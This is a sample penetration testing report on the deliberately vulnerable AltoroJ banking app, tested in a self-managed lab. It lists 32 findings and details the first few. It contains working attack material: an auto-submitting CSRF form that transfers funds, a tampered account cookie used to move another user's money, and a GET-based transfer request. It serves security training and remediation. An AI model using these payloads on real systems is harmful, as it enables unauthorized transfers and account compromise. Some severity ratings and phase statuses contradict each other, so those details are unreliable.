# Sample Web Application Penetration Testing Report

## Altoro Mutual

**Classification:** Public Portfolio\
**Prepared by:** Shan Shan\
**Assessment Period:** 10/30/2026 – 12/28/2026\
**Report Date:** 12/28/2026\
**Version:** 1.0\
**Status:** Final

---

## Document Control

| Version | Date | Author | Description |
|---|---|---|---|
| 0.1 | | | Initial draft |
| 1.0 | 12/28/2026 | Shan Shan | Final report with 32 findings |

## Table of Contents

1. [Executive Summary](#1-executive-summary)
2. [Assessment Objectives](#2-assessment-objectives)
3. [Scope and Limitations](#3-scope-and-limitations)
4. [Application Overview](#4-application-overview)
5. [Testing Methodology](#5-testing-methodology)
6. [Risk Rating Methodology](#6-risk-rating-methodology)
7. [Summary of Findings](#7-summary-of-findings)
8. [Detailed Vulnerability Findings](#8-detailed-vulnerability-findings)
9. [Remediation Roadmap](#9-remediation-roadmap)
10. [Conclusion](#10-conclusion)
11. [Appendices](#11-appendices)

---

## 1. Executive Summary

The assessment identified **32 confirmed findings** in AltoroJ. The most serious risks involve unauthorized access to customer accounts and administrative functions. The first remediation priority is to ensure that the server verifies who is making each request and what that person is allowed to do.

### 1.1 Assessment Overview

AltoroJ is a deliberately vulnerable banking application used for security training. The assessment examined how well it protects customer information, account access and transaction integrity. The assessor used designated
demo accounts and synthetic data in a self-managed lab, supported by a focused review of the application source code.

The public demo became unavailable during early testing. Work continued in the local lab. The remote version and configuration could not be verified, so the local results cannot be generalized to the public demo.

### 1.2 Overall Security Posture

The tested controls did not reliably separate customer and administrator privileges or restrict access to individual accounts. In a banking environment, these weaknesses could compromise both customer privacy and the accuracy of financial records.

Of the 32 findings, **9 are Critical, 10 High, 8 Medium and 4 Low**. The remaining finding, F-006, is rated **Low/Informational**. These counts include preliminary ratings and a conditional Critical rating for F-022. Confirmation of a finding does not establish that every potential financial impact occurred.

### 1.3 Key Risks

- **Account control.** Weak authentication and authorization could allow someone to take control of an account or exercise administrative privileges.
- **Customer privacy.** Inadequate access checks and unmasked card numbers could expose sensitive financial information.
- **Transaction integrity.** Weak safeguards around transfers could allow unintended transactions or discrepancies in account records.

### 1.4 Key Recommendations

1. **Restore access controls first.** Require server-side permission and account ownership checks for sensitive actions. Use parameterized database queries throughout the application.
2. **Protect customer data.** Mask card numbers, limit sensitive data in responses and keep internal error details out of customer-facing pages.
3. **Safeguard transfers.** Verify customer intent, validate amounts and apply related balance changes as a single transaction. Include these safeguards in regression tests before closing the findings.

## 2. Assessment Objectives

- Identify security weaknesses in the web application and its APIs.
- Evaluate authentication, session management, and authorization controls.
- Assess input validation and business logic security.
- Validate exploitability and potential business impact in the authorized environment.
- Provide actionable remediation recommendations.


## 3. Scope and Limitations

### 3.1 In-Scope Assets

| Asset ID | Application / URL | Environment | Testing Scope |
|---|---|---|---|
| A-01 | https://demo.testfire.net | Remote Demo Environment | Reconnaissance, application mapping, and partial enumeration and fuzzing |
| A-02 | http://127.0.0.1:8082/altoromutual | Local Lab Environment | Web application and REST API penetration testing |
| A-03 | AltoroJ Application Source Code | Local Source Repository | Security-focused source code review |

### 3.2 Out-of-Scope Assets and Activities

- Systems and services outside the designated application scope.
- Host operating system and network infrastructure security assessment.
- Comprehensive third-party dependency security assessment.
- Social engineering and phishing attacks.
- Denial-of-Service (DoS) and Distributed Denial-of-Service (DDoS) attacks.
- Destructive testing against the remote demo environment.


### 3.3 Assessment Context

| Attribute | Details |
|---|---|
| Assessment Type | Source Code-Assisted Web Application Penetration Testing |
| Remote Environment Testing Context | Publicly accessible demonstration application provided by HCL Technologies Ltd. for demonstrating web application security testing capabilities. |
| Local Environment Authorization | Self-managed laboratory environment using an intentionally vulnerable application under the assessor's control. |
| Local Application Source Repository | [HCL-TECH-SOFTWARE/AltoroJ](https://github.com/HCL-TECH-SOFTWARE/AltoroJ) |
| Local Application Version | v3.2-8-g1919476 |
| Local Application Commit | `19194760d39f1c0cce597818a218900938451223` |
| Local Configuration | Modified `WebContent/WEB-INF/app.properties` |
| Local REST API Version | 1.0.2 (as declared in the Swagger definition) |
| Remote Application Version | Not independently verified. |
| Test Data | Designated demo accounts and synthetic application data. |

**Reference:** [Altoro Mutual Official Website](https://demo.testfire.net) - Website Disclaimer.


### 3.4 Limitations

- **Remote Environment Availability:** The assessment initially targeted the remote demo environment. During Phase 3 (Enumeration and Fuzzing), the remote server became unavailable, and testing was subsequently continued in the local lab environment.

- **Environment Differences:** The remote and local deployments may differ in application version, configuration, database contents, and security controls. Findings confirmed in one environment should not be assumed to apply to the other without independent validation.

- **Source Code Review Coverage:** Source code review was security-focused and did not constitute an exhaustive audit of the entire codebase.

- **Testing Coverage:** Testing depth varied based on endpoint functionality, available source code, attack surface, and identified security risks.

- **Point-in-Time Assessment:** The results reflect the tested application versions and configurations during the assessment period. The absence of identified vulnerabilities does not guarantee the absence of security weaknesses.


## 4. Application Overview

### 4.1 Application Description

Altoro Mutual (AltoroJ) is an intentionally vulnerable web application that simulates an online banking system for demonstrating application security testing capabilities.

The application provides a traditional web interface and REST APIs supporting the following business functions:

- User authentication and session management
- Bank account information and balance inquiries
- Transaction history and account activity
- Fund transfers between bank accounts
- Customer feedback submission and retrieval
- User account administration
- Password management

The application supports three primary access levels: unauthenticated users, authenticated users, and administrators.

Designated demonstration accounts and synthetic banking data are used within the assessment environments.

### 4.2 Technology Stack

| Component | Technology | Evidence / Confidence |
|---|---|---|
| Frontend | HTML, CSS, JavaScript | HTML responses, JavaScript discovery, and frontend source code / High |
| Server-Side Rendering | JavaServer Pages (JSP) | JSP endpoints and local JSP source code / High |
| Backend | Java, Java Servlet API | Servlet source code and `web.xml` / High |
| REST API | JAX-RS | REST API source code and JAX-RS annotations / High |
| JSON Processing | Apache Wink JSON4J | Java imports and JSON processing in `FeedbackAPI.java` / High |
| API Documentation | Swagger 2.0 | `WebContent/swagger/properties.json` / High |
| Remote Application Server | Apache Tomcat / Coyote | Nmap service fingerprinting and HTTP response headers / Medium |
| Local Application Server | Apache Tomcat | Local Tomcat configuration / High |
| Database | Apache Derby | Local `service.properties` and SQL error messages / High |
| Web Authentication | Form-based username and password authentication | Login form and captured HTTP requests / High |
| API Authentication | Bearer token-based authentication | Swagger API definition / High (documented mechanism) |
| Session Management | Java HTTP Session, JSESSIONID cookie | HTTP response headers and Servlet/JSP source code / High |
| Data Formats | HTML, JSON, URL-encoded form data | Captured HTTP traffic and Swagger definition / High |

### 4.3 Application Architecture and Modules

#### Application Architecture

Altoro Mutual follows a traditional Java-based web application architecture consisting of three logical layers:

- **Presentation Layer:** HTML, CSS, JavaScript, and JSP pages providing the browser-based user interface.

- **Application Layer:** Java Servlets, REST API resources, and supporting Java classes responsible for request processing, authentication, authorization, and business logic.

- **Data Layer:** Database access and persistence components responsible for storing and retrieving user information,bank accounts, transactions, and customer feedback.

The application exposes business functionality through both traditional web endpoints and REST API endpoints.

#### Application Modules

| Module | Description |
|---|---|
| Public Website | Publicly accessible pages, navigation, and general banking information |
| Authentication and Session Management | User login, logout, identity verification, and session management |
| Account Management | Bank account information and balance inquiries |
| Transaction Management | Transaction history and account activity |
| Fund Transfer | Transfer of funds between bank accounts |
| Customer Feedback | Customer feedback submission and retrieval |
| User Preferences | Customization of user preferences |
| Administration | User account creation, password management, and administrative operations |
| System Utilities | Server status checks and supporting application utilities |
| REST API | Programmatic access to supported application functions |

#### Application Mapping Diagram

![Application Mapping](./images/Altoro_Mutual_Application_Mapping.drawio.png)

### 4.4 User Roles

The following user roles were identified during application
mapping and used to evaluate authentication, authorization,
and access control mechanisms.

| Role | Description | Intended Access Level |
|---|---|---|
| Unauthenticated User | A visitor without an authenticated session | Public pages, login functionality, and publicly available services |
| Authenticated User | A standard banking customer with an authenticated session | Authorized bank account information, transaction history, fund transfers, and user preferences |
| Administrator | An authenticated user with administrative privileges | Administrative functions, including user account creation and password management |

#### Assessment Test Accounts

| Username | Role | Testing Purpose |
|---|---|---|
| `jsmith` | Authenticated User | Standard user functionality and access control testing |
| `sspeed` | Authenticated User | Cross-user authorization and horizontal privilege escalation testing |
| `tuser` | Authenticated User | Additional standard user testing |
| `admin` | Administrator | Administrative functionality and vertical privilege escalation testing |

The assessment evaluates whether the application enforces
the intended access boundaries between these user roles.


## 5. Testing Methodology

### 5.1 Methodology and References

The assessment follows a structured, risk-based penetration testing methodology, incorporating applicable test cases from the OWASP Web Security Testing Guide (WSTG).

The methodology combines manual security testing, automated security testing, and security-focused source code review.

Testing techniques are selected based on application functionality, available source code, attack surface,
business criticality, and identified security risks.

The testing phases are iterative and may overlap. Potential vulnerabilities identified during any phase are manually validated and documented where applicable.

#### Methodology Reference

- [OWASP Web Security Testing Guide (WSTG)](https://owasp.org/www-project-web-security-testing-guide/)

#### Assessment Phases

| Phase | Testing Activities | Remote Environment | Local Environment |
|---|---|---|---|
| 1. Reconnaissance | DNS enumeration, service fingerprinting, WAF detection, TLS and HTTP header inspection | Completed | |
| 2. Application Mapping | Application modules, endpoints, user roles, business workflows, and attack surface identification | Completed | |
| 3. Enumeration & Fuzzing | Directory, file, endpoint, parameter, HTTP method, and data format enumeration and fuzzing | Partially Completed | In Progress |
| 4. Authentication & Authorization | Authentication mechanisms, session management, horizontal and vertical access control | Not Performed | |
| 5. Input Validation & Injection | Input validation, SQL injection, XSS, and other applicable injection tests | Not Performed | |
| 6. Business Logic & Workflow | Business rule validation, transaction integrity, race conditions, and workflow security | Not Performed | |
| 7. Validation & Reporting | Vulnerability reproduction, impact validation, risk rating, and remediation recommendations | | In Progress |

### 5.2 Tools Used

| Tool | Version | Purpose |
|---|---|---|
| WHOIS | | Domain registration information lookup |
| dig | | DNS record enumeration and DNS zone transfer testing |
| Subfinder | | Passive subdomain enumeration |
| crt.sh | N/A | Certificate Transparency log enumeration |
| Nmap | 7.993 | Port scanning, service fingerprinting, and OS detection |
| WAFW00F | 2.4.2 | Web Application Firewall detection |
| curl | | HTTP request testing, response header inspection, and endpoint verification |
| OpenSSL | | TLS certificate inspection |
| OWASP ZAP | | HTTP traffic interception, spidering, AJAX spidering, and forced browsing |
| Burp Suite | | HTTP traffic analysis, manual security testing, endpoint validation, and fuzzing |
| Burp Param Miner | | Hidden and undocumented parameter discovery |
| Burp Sequencer | Included in Burp Suite | Session token randomness analysis |
| ffuf | | Parameter and endpoint fuzzing |
| sqlmap | | Automated SQL injection detection and validation |
| LinkFinder | | JavaScript endpoint discovery |
| Python | | Custom automation, endpoint extraction, parameter inventory, and data processing |
| Beautiful Soup | | HTML parsing and endpoint extraction |
| jq | | JSON response parsing and data extraction |
| ripgrep (rg) | | Security-focused source code analysis |
| Browser Developer Tools | | Client-side analysis, cookie inspection, and browser storage inspection |
| SecLists | | Security testing wordlists |
| Custom Wordlists | N/A | Application-specific endpoint and parameter fuzzing |

#### Custom Testing Scripts

| Script | Purpose |
|---|---|
| `extract_endpoints.py` | Extract and deduplicate endpoints from exported Burp Suite HTTP responses |
| `extract_parameters.py` | Consolidate endpoint parameters from HTTP traffic, enumeration results, and Swagger documentation |
| Custom CSV Processing Scripts | Filter, deduplicate, classify, and organize HTTP request records |
| Custom Fuzzing Wordlists | Support application-specific endpoint discovery and parameter testing |

### 5.3 Testing Coverage

The following testing coverage matrices summarize the security testing activities performed during the assessment.

Testing depth is determined by application functionality, business criticality, attack surface, and identified security risks.

Detailed test cases, HTTP requests and responses, and supporting evidence are maintained in the assessment testing notes.

#### 5.3.1 Application-Level Testing

| Module / Component | Test Category | Environment | Result | Evidence / Finding ID |
|---|---|---|---|---|
| DNS | DNS Enumeration and Zone Transfer | Remote | Tested - No Finding Observed | Phase 1 |
| Infrastructure | Host and Service Fingerprinting | Remote | Tested | Phase 1 |
| Infrastructure | Virtual Host Enumeration | Remote | Tested - No Finding Observed | Phase 1 |
| WAF | WAF Detection | Remote | No WAF Detected | Phase 1 |
| HTTPS | TLS Certificate Validation | Remote | Finding Confirmed | TBD |
| Application | Application Mapping | Remote | Completed | Phase 2 |
| Application | Directory and Endpoint Enumeration | Remote / Local | In Progress | Phase 3 |
| Session Management | Session Token Structure and Randomness | Local | Tested - No Finding Observed | Phase 4 |
| Session Management | Cookie Security Attributes | Local | Observations Recorded | Phase 4 |
| Session Management | Session Fixation | Local | Further Validation Required | Phase 4 |
| Session Management | Session Token Exposure | Local | Tested - No Finding Observed | Phase 4 |
| Session Management | Idle Session Timeout | Local | Tested - No Finding Observed | Phase 4 |
| Session Management | Absolute Session Timeout | Local | Not Tested | |
| Session Management | Logout Invalidation | Local | Finding Confirmed | TBD |
| Session Management | Concurrent Sessions | Local | Partially Tested | Phase 4 |
| Session Management | Session Invalidation after Password Change | Local | Not Tested | |
| Session Management | Session Puzzling | Local | Not Tested | |

#### 5.3.2 Endpoint-Level Testing

| Module / Endpoint | Test Category | Environment | Result | Evidence / Finding ID |
|---|---|---|---|---|
| POST /doLogin | Hidden Parameter Discovery | Local | Tested - No Finding Observed | Phase 3 |
| POST /doLogin | Parameter Presence, Value and Type Fuzzing | Local | Tested - No Finding Observed | Phase 3 |
| POST /doLogin | HTTP Method Fuzzing | Local | Tested - No Finding Observed | Phase 3 |
| POST /doLogin | Data Format Fuzzing | Local | Partially Tested | Phase 3 |
| POST /doLogin | SQL Injection | Local | Finding Confirmed | F-010 |
| POST /doLogin | Authentication Bypass | Local | Finding Confirmed | F-010 |
| POST /doLogin | Username Enumeration | Local | Tested - No Finding Observed | Phase 5 |
| POST /doLogin | XSS | Local | Tested - No Finding Observed | Phase 5 |
| POST /doLogin | Rate Limiting | Local | Finding Confirmed | F-011 |
| POST /doLogin | Account Lockout | Local | Finding Confirmed | F-012 |
| POST /bank/doTransfer | Hidden Parameter Discovery | Local | Tested - No Finding Observed | Phase 3 |
| POST /bank/doTransfer | Parameter Presence, Value and Type Fuzzing | Local | Finding Confirmed | F-004, F-009 |
| GET /bank/doTransfer | HTTP Method Fuzzing / Unsafe State-Changing Operation | Local | Finding Confirmed - State Change Pending Validation | F-001 |
| POST /bank/doTransfer | Data Format Fuzzing | Local | Partially Tested | Phase 3 |
| POST /bank/doTransfer | Authentication Enforcement | Local | Tested - No Finding Observed | Phase 4 |
| POST /bank/doTransfer | Authorization Enforcement / IDOR | Local | Finding Confirmed | F-003 |
| POST /bank/doTransfer | Client-Side Authorization Tampering | Local | Finding Confirmed | F-003 |
| POST /bank/doTransfer | CSRF | Local | Finding Confirmed | F-002 |
| POST /bank/doTransfer | SQL Injection | Local | Tested - No Finding Observed | Phase 5 |
| POST /bank/doTransfer | Improper Error Handling / Information Disclosure | Local | Finding Confirmed | F-004 |
| POST /bank/doTransfer | Race Condition / Transaction Atomicity | Local | Finding Confirmed - Financial Impact Pending Validation | F-005 |
| POST /bank/doTransfer | Business Logic / Monetary Input Validation | Local | Finding Confirmed - Persistence Pending Validation | F-009 |
| GET /bank/doTransfer | Workflow Bypass | Local | Not Applicable | Phase 6 |
| GET /bank/showAccount | Hidden Parameter Discovery | Local | Tested - No Finding Observed | Phase 3 |
| GET /bank/showAccount | Parameter Presence, Value and Type Fuzzing | Local | Finding Confirmed | F-007 |
| GET /bank/showAccount | Authentication Enforcement | Local | Tested - No Finding Observed | Phase 4 |
| GET /bank/showAccount | Authorization Enforcement / IDOR | Local | Finding Confirmed | F-007 |
| GET /bank/showAccount | Client-Side Authorization Tampering | Local | Inconclusive | Phase 4 |
| GET /bank/showAccount | SQL Injection | Local | Tested - No Finding Observed | Phase 5 |
| GET /bank/showAccount | XSS | Local | Tested - No Finding Observed | Phase 5 |
| GET /bank/showAccount | CORS Misconfiguration | Local | Tested - No Finding Observed | Phase 5 |
| GET /bank/showAccount | HTTP Parameter Pollution | Local | Tested - No Finding Observed | Phase 5 |
| GET /bank/showAccount | Host Header Injection | Local | Tested - No Finding Observed | Phase 5 |
| GET /bank/showAccount | Sensitive Data Exposure / Credit Card Masking | Local | Finding Confirmed | F-008 |
| POST /sendFeedback | Hidden Parameter Discovery | Local | Tested - No Finding Observed | Phase 3 |
| POST /sendFeedback | Reflected XSS | Local | Finding Confirmed | F-013 |
| POST /sendFeedback | Stored XSS - Injection Point | Local | Finding Confirmed | F-014 |
| POST /sendFeedback | SQL Injection | Local | Finding Confirmed | F-015 |
| GET /admin/feedbackReview.jsp | Stored XSS - Execution Point | Local | Finding Confirmed | F-014 |
| POST /bank/ccApply | SQL Injection | Local | Finding Confirmed | F-016 |
| POST /bank/ccApply | Password Verification | Local | Finding Confirmed | F-016 |
| GET /bank/applysuccess.jsp | Direct Page Access / Workflow Bypass | Local | Finding Confirmed | F-017 |
| GET /bank/applysuccess.jsp | Password Revalidation | Local | Finding Confirmed | F-017 |
| POST /admin/addAccount | SQL Injection | Local | Finding Confirmed | F-018 |
| POST /admin/addAccount | Improper Error Handling / Database Information Disclosure | Local | Finding Confirmed | F-019 |
| POST /admin/addAccount | CSRF | Local | Finding Confirmed | F-020 |
| POST /admin/addAccount | Authorization Enforcement / BFLA | Local | Finding Confirmed | F-021 |
| POST /admin/addAccount | Vertical Privilege Escalation | Local | Finding Confirmed | F-021 |
| POST /admin/addAccount | Stored XSS - Injection Point | Local | Finding Confirmed | F-022 |
| GET /bank/main.jsp | Stored XSS - Execution Point | Local | Finding Confirmed | F-022 |
| POST /admin/changePassword | Session Invalidation after Password Change | Local | Finding Confirmed | F-023 |
| POST /admin/changePassword | Authorization Enforcement / BFLA | Local | Finding Confirmed | F-024 |
| POST /admin/changePassword | Vertical Privilege Escalation | Local | Finding Confirmed | F-024 |
| POST /admin/changePassword | SQL Injection | Local | Finding Confirmed | F-025 |
| POST /admin/changePassword | CSRF | Local | Finding Confirmed | F-026 |
| POST /admin/changePassword | Current Password Verification / Re-authentication | Local | Finding Confirmed | F-027 |
| POST /admin/changePassword | Password Policy Enforcement | Local | Finding Confirmed | F-028 |
| POST /admin/addUser | Stored XSS - Injection Point | Local | Finding Confirmed | F-029 |
| GET /admin/admin.jsp | Stored XSS - Execution Point | Local | Finding Confirmed | F-029 |
| POST /admin/addUser | SQL Injection | Local | Finding Confirmed | F-030 |
| POST /admin/addUser | Authorization Enforcement / BFLA | Local | Finding Confirmed | F-031 |
| POST /admin/addUser | Vertical Privilege Escalation | Local | Finding Confirmed | F-031 |
| POST /admin/addUser | CSRF | Local | Finding Confirmed | F-032 |

## 6. Risk Rating Methodology

The table below shows the CVSS v4.0 base score ranges used as a reference in this report. Section 7 includes preliminary ratings. Where a score is marked `TBD`, the severity label alone does not establish a numerical score.

| Severity | CVSS v4.0 Base Score |
|---|---|
| Critical | 9.0–10.0 |
| High | 7.0–8.9 |
| Medium | 4.0–6.9 |
| Low | 0.1–3.9 |
| None | 0.0 |
| Informational | Not scored |

Note on Severity Overrides: Final severity ratings are anchored to the CVSS v4.0 base score ranges above, but may be elevated based on banking-specific business impact—such as direct unauthorized fund creation (double-spending) or privilege-escalation chains affecting administrative accounts.


## 7. Summary of Findings

### 7.1 Findings by Severity

All 32 findings in Section 8 are confirmed. The totals include preliminary and provisional ratings. F-006 is counted once under Low/Informational, separately from Low and Informational. The Critical count includes F-022 under the condition stated in its detailed finding.

| Critical | High | Medium | Low | Informational | Low/Informational | Total |
|---|---|---|---|---|---|---|
| 9 | 10 | 8 | 4 | 0 | 1 | 32 |

### 7.2 Confirmed Findings

Each ID links to its detailed finding in Section 8. TBD indicates a pending asset assignment or CVSS score.

| Finding ID | Vulnerability | Affected Asset | Severity | CVSS | Status |
|---|---|---|---|---|---|
| [F-001](#detail-cand-001) | Sensitive State-Changing Operation Accessible via GET Method | A-02 | Medium (Provisional) | 5.3 | Confirmed |
| [F-002](#detail-f-001) | Cross-Site Request Forgery (CSRF) in Fund Transfer Function | A-02 | High | 7.1 | Confirmed |
| [F-003](#detail-cand-002) | IDOR via Client-Controlled Account Cookie | A-02 | Critical (Provisional) | 7.1 | Confirmed |
| [F-004](#detail-f-002) | Information Disclosure via Improper Error Handling | A-02 | Low | 5.3 | Confirmed |
| [F-005](#detail-cand-003) | Race Condition in Fund Transfer Leading to Double-Spending | A-02 | Critical | 7.1   | Confirmed |
| [F-006](#detail-cand-004) | Potential Session Fixation Due to Missing Session ID Rotation | A-02 | Low/Informational | 2.3 | Confirmed |
| [F-007](#detail-f-003) | Broken Object-Level Authorization (IDOR) Leading to Unauthorized Bank Account Access | A-02 | High | 7.1 | Confirmed |
| [F-008](#detail-f-004) | Exposure of Unmasked Credit Card Numbers | A-02 | Low (Preliminary) | 2.3 | Confirmed |
| [F-009](#detail-cand-005) | Improper Monetary Input Validation Allows NaN Transfer Amounts | A-02 | Medium (Preliminary) | TBD | Confirmed |
| [F-010](#detail-f-005) | SQL Injection Leading to Authentication Bypass and Unauthorized Administrator Access | A-02 | Critical | TBD | Confirmed |
| [F-011](#detail-f-006) | Missing Rate Limiting on Login Endpoint | A-02 | Medium | TBD | Confirmed |
| [F-012](#detail-f-007) | Missing Account Lockout Mechanism | A-02 | Medium | TBD | Confirmed |
| [F-013](#detail-doc-001) | Reflected Cross-Site Scripting (XSS) in Feedback Submission Function | A-02 | Medium (Preliminary) | TBD | Confirmed |
| [F-014](#detail-doc-002) | Stored Cross-Site Scripting (XSS) in Administrative Feedback Review Function | A-02 | High (Preliminary) | TBD | Confirmed |
| [F-015](#detail-doc-003) | SQL Injection in Feedback Submission Function | A-02 | High (Preliminary) | TBD | Confirmed |
| [F-016](#detail-doc-004) | SQL Injection in Credit Card Application Password Verification | A-02 | High (Provisional) | TBD | Confirmed |
| [F-017](#detail-doc-005) | Direct Access to Credit Card Application Success Page Without Password Revalidation | A-02 | Low (Provisional) | TBD | Confirmed |
| [F-018](#detail-doc-006) | Conditional Error-Based SQL Injection in Administrative Account Creation | A-02 | High (Confirmed) | TBD | Confirmed |
| [F-019](#detail-doc-007) | Information Disclosure via Verbose Database Error Messages | A-02 | Medium | TBD | Confirmed |
| [F-020](#detail-doc-008) | Cross-Site Request Forgery (CSRF) in Administrative Account Creation | A-02 | High | TBD | Confirmed |
| [F-021](#detail-doc-009) | Broken Access Control — Missing Function-Level Authorization on Administrative Endpoint | A-02 | Critical | TBD | Confirmed |
| [F-022](#detail-doc-010) | Stored Cross-Site Scripting (XSS) via Account Type Parameter in Administrative Account Creation | A-02 | Critical (conditional) | TBD | Confirmed |
| [F-023](#detail-doc-011) | Authenticated Session Remains Valid After Account Password Change | A-02 | Medium | TBD | Confirmed |
| [F-024](#detail-doc-012) | Vertical Privilege Escalation — Low-Privileged User Can Change Administrator Password | A-02 | High | TBD | Confirmed |
| [F-025](#detail-doc-013) | SQL Injection in Password-Change Function (Error-Based Blind) | A-02 | Critical | TBD | Confirmed |
| [F-026](#detail-doc-014) | Cross-Site Request Forgery on Password-Change Function | A-02 | High | TBD | Confirmed |
| [F-027](#detail-doc-015) | Password Change Does Not Require the Current Password | A-02 | Medium | TBD | Confirmed |
| [F-028](#detail-doc-016) | Weak Password Policy | A-02 | Low | TBD | Confirmed |
| [F-029](#detail-doc-017) | Stored Cross-Site Scripting in User Management (addUser) | A-02 | High | TBD | Confirmed |
| [F-030](#detail-doc-018) | SQL Injection in User Creation (addUser, Error-Based Blind) | A-02 | Critical | TBD | Confirmed |
| [F-031](#detail-doc-019) | Broken Access Control in User Creation Function | A-02 | Critical | TBD | Confirmed |
| [F-032](#detail-doc-020) | Cross-Site Request Forgery (CSRF) in User Creation Function | A-02 | Critical | TBD | Confirmed |

## 8. Detailed Vulnerability Findings

Each heading uses the identifier from Section 7. 

<ol type="1">

<a id="detail-cand-001"></a>

### <li>F-001 — Sensitive State-Changing Operation Accessible via GET Method</li>

**Severity:** Medium (Provisional)

**Affected Endpoint:** `GET /altoromutual/bank/doTransfer`

**CWE:** CWE-352 (Related)

**OWASP WSTG:** WSTG-CONF-06, WSTG-SESS-05

#### Description

The `doTransfer` endpoint accepts both GET and POST requests for fund transfer operations. This violates RFC 9110 §9.2.1, which defines GET as a safe HTTP method that should not be used to request state changes.

#### Evidence

The original POST request was converted into a GET request with parameters moved to the query string.

```http
GET /altoromutual/bank/doTransfer?fromAccount=800003&toAccount=800002&transferAmount=200&transfer=Transfer+Money HTTP/1.1
Host: 127.0.0.1:8082
Cookie: JSESSIONID=...
```

The application returned the same transfer success message as the POST request.

Actual account balance changes are pending verification.

#### Impact

Allowing fund transfers via GET increases the potential attack surface for CSRF and unintended transactions.

Transaction parameters may also be exposed through browser history, server logs, and intermediary systems.

#### Remediation

- Restrict the endpoint to POST requests only.
- Reject GET requests with `405 Method Not Allowed`.
- Implement server-side CSRF token validation.
- Configure appropriate SameSite session cookie attributes.

---

<a id="detail-f-001"></a>

### <li>F-002 — Cross-Site Request Forgery (CSRF) in Fund Transfer Function</li>

**Severity:** High

**Affected Endpoint:** `POST /altoromutual/bank/doTransfer`

**CWE:** CWE-352 (Cross-Site Request Forgery)

**OWASP WSTG Reference:** WSTG-SESS-05

#### Description

The `doTransfer` endpoint, which performs sensitive fund transfer operations, does not implement any CSRF protection mechanisms. The application relies solely on session cookies (`JSESSIONID`) for authentication, with no CSRF token validation, no `SameSite` cookie attribute, and no server-side validation of the `Origin`/`Referer` headers.

#### Root Causes Identified

| Protection Mechanism | Status | Evidence |
|---|---|---|
| CSRF Token | Absent | Form source contains only `fromAccount`, `toAccount`, `transferAmount`, `transfer` fields — no hidden anti-CSRF token |
| SameSite Cookie Attribute | Absent | `Set-Cookie: JSESSIONID=...; Path=/altoromutual; HttpOnly` — no `SameSite` directive |
| Referer/Origin Validation | Absent | Request replayed with `Referer` header stripped — server still returned "transfer success" |
| Cross-Origin PoC | Successful | Auto-submitting HTML form hosted on a different origin (`http://127.0.0.1:9000`) successfully triggered a fund transfer on the victim's authenticated session |

#### Proof of Concept

```html
<html>
  <!-- CSRF PoC - generated by Burp Suite Professional -->
  <body>
    <form action="http://127.0.0.1:8082/altoromutual/bank/doTransfer" method="POST">
      <input type="hidden" name="fromAccount" value="800003" />
      <input type="hidden" name="toAccount" value="800002" />
      <input type="hidden" name="transferAmount" value="200" />
      <input type="hidden" name="transfer" value="Transfer&#32;Money" />
      <input type="submit" value="Submit request" />
    </form>
    <script>
      history.pushState('', '', '/');
      document.forms[0].submit();
    </script>
  </body>
</html>
```

**Steps to Reproduce:**

1. Victim logs into AltoroMutual and has an active, valid `JSESSIONID` session.
2. Attacker hosts the PoC page above on a separate origin (demonstrated locally via `python3 -m http.server 9000`).
3. Victim's browser loads the attacker page (e.g. via a phishing link or embedded iframe).
4. The form auto-submits on page load via JavaScript; no user interaction required beyond loading the page.
5. The browser automatically attaches the victim's `JSESSIONID` cookie to the cross-origin POST request.
6. The server processes the request without validating any anti-CSRF control, and the transfer completes successfully — confirmed via response: `"200.0 was successfully transferred from Account 800003 into Account 800002"`.

#### Impact

An attacker can force an authenticated victim to unknowingly transfer funds between accounts simply by getting them to load a malicious web page or email — no credential theft or direct interaction with the banking interface is required. Combined with the application's lack of IDOR controls (see Authorization Testing findings), this could potentially be chained to exfiltrate funds to attacker-controlled accounts if account ownership validation is also broken.

#### Remediation

- Implement per-session, per-request CSRF tokens validated server-side on all state-changing operations.
- Set `SameSite=Lax` (minimum) or `SameSite=Strict` on session cookies.
- Validate `Origin` and `Referer` headers server-side as a defense-in-depth measure (not a sole control).
- Require re-authentication (password or MFA) for high-value sensitive operations such as fund transfers.

---

<a id="detail-cand-002"></a>

### <li>F-003 — IDOR via Client-Controlled Account Cookie</li>

**Severity:** Critical (Provisional)

**Affected Endpoint:** `POST /altoromutual/bank/doTransfer`

**CWE:** CWE-565, CWE-639

**OWASP WSTG Reference:** WSTG-ATHZ-04

#### Description

The application stores the authenticated user's bank account information, including account identifiers, account types, and balances, in a client-side cookie (`AltoroAccounts`).

The cookie is Base64-encoded without apparent integrity protection. The server appears to trust the account list
contained in this cookie instead of validating account ownership against the authenticated user's identity.

By modifying the cookie to include another user's account identifier, an authenticated attacker may bypass account
ownership validation and initiate unauthorized fund transfers.

This violates the fundamental access control principle that authorization decisions must be enforced server-side
on every request, independently of client-controlled data (OWASP Top 10 A01:2021 – Broken Access Control).

#### Evidence / Proof of Concept

**Original `AltoroAccounts` cookie (admin session, decoded):**

```
800000~Corporate~4.943318361E7|800001~Checking~3055820.44
```

**Tampered cookie (jsmith's savings account appended):**

```
800000~Corporate~4.943318361E7|800001~Checking~3055820.44|800002~Savings~12004.42
```

**HTTP Request:**

```http
POST /altoromutual/bank/doTransfer HTTP/1.1
Host: 127.0.0.1:8082
Cookie: JSESSIONID=...; AltoroAccounts=<Base64 of tampered account list>
Content-Type: application/x-www-form-urlencoded

fromAccount=800002&toAccount=800001&transferAmount=<amount>&transfer=Transfer+Money
```

**Observed Result:**

The server accepted account `800002`, which belongs to `jsmith`, as the source account and returned a successful
transfer message for the transfer into `admin`'s account `800001`.

Actual account balance changes and transaction records are pending verification.

#### Impact

An authenticated attacker may bypass account-level authorization controls and transfer funds from other
users' bank accounts into their own account, potentially resulting in financial loss and compromising the
integrity of financial transactions.

#### Remediation

- Validate account ownership server-side against the authenticated user's identity on every transfer request.
- Never use client-controlled cookies as the authoritative source for authorization decisions.
- Reject unauthorized account operations using deny-by-default approach.
- Remove unnecessary sensitive account information from client-side cookies.

---

<a id="detail-f-002"></a>

### <li>F-004 — Information Disclosure via Improper Error Handling</li>

**Severity:** Medium

**Affected Endpoint:** `POST /altoromutual/bank/doTransfer`

**Affected Parameters:** `toAccount`, `transferAmount`

**CWE:** CWE-209 (Generation of Error Message Containing Sensitive Information)

**OWASP WSTG Reference:** WSTG-ERRH-02

#### Description

The application fails to properly handle invalid numeric input. When a non-numeric value is submitted, the server
returns an HTTP 500 response containing a detailed Java stack trace.

#### Evidence

Submitting `transferAmount=abc` triggers the following error:

```java
java.lang.NumberFormatException: For input string: "abc"
java.lang.Double.parseDouble(Double.java:538)
java.lang.Double.valueOf(Double.java:502)
